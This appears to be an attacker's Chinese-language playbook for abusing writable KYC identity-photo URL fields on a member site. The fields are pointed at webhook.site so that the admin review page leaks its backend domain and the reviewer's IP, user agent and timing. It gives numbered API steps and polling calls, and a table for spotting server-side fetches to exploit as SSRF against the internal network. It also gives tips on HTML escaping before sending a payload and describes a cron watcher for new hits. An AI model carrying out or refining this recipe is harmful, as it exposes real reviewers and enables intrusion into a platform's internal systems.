# 实名审核回调：用 KYC 图片字段钓审核端

## 原理

会员端的 `front_pic_idCard` / `back_pic_idCard` / `hand_pic_idCard` 是可写字段；审核后台打开实名页时会渲染成 `<img src=...>`。把值换成我们的 webhook，就能拿到：

- **referer = 审核页面所在域名（后台域名）**
- 审核人 **IP / UA / 时间**
- 浏览器侧 vs 服务端侧（有无 referer、`sec-fetch-dest`）

## 配方

1. 建 webhook：`POST https://webhook.site/token` → `{"uuid": "..."}`；URL = `https://webhook.site/<uuid>`。
2. 每个字段用不同路径（`/front` `/back` `/hand`），区分哪个字段被加载。
3. `setUserInfo` 写入（需先过实名前校验）。
4. 轮询：`GET https://webhook.site/token/<uuid>/requests?sorting=newest`。
5. 读 `headers.referer`（webhook.site 返回**数组**，取 `[0]`）、`ip`、`user_agent`、`sec-fetch-dest`。

## 判读

| 现象 | 含义 |
|---|---|
| `sec-fetch-dest: image` + referer=目标域 | 审核页用 `<img>` 加载 → **不会执行 JS** |
| 无 referer | 服务端抓取（真 SSRF）→ 可打内网 |
| referer 是 A 域但不是后台 | 可能只是客户端自己看资料，**别当后台** |
| 住宅/移动 IP + 浏览器 UA | 人工审核端 |
| 同一 IP/UA 多次 | 同一审核人，可等下一次 |

## 坑

- **输入会被 HTML 转义**：`< > " '` → `&lt; &quot;`；后台不 `htmlspecialchars_decode` 就不成立。先发干净 URL 确认能加载，再发 payload。
- **SVG 在 `<img>` 里不执行 JS**；`javascript:` 在 `<img src>` 里也不执行。
- **跨域 referer 被裁成 origin**（referrer-policy），只能拿域名拿不到路径。
- **别把「客户端打开页面」当「后台审核」**：先对 UA/IP 与运营方是否一致。
- 账号一旦「已实名」，`setUserInfo` 回「已实名，无需重复实名」，**字段改不了**——提交前想好每个字段放什么。

## 哨兵

`scripts/webhook_watch.py` + cron（no_agent，every 10m）：无新增不输出，referer 一变就报。
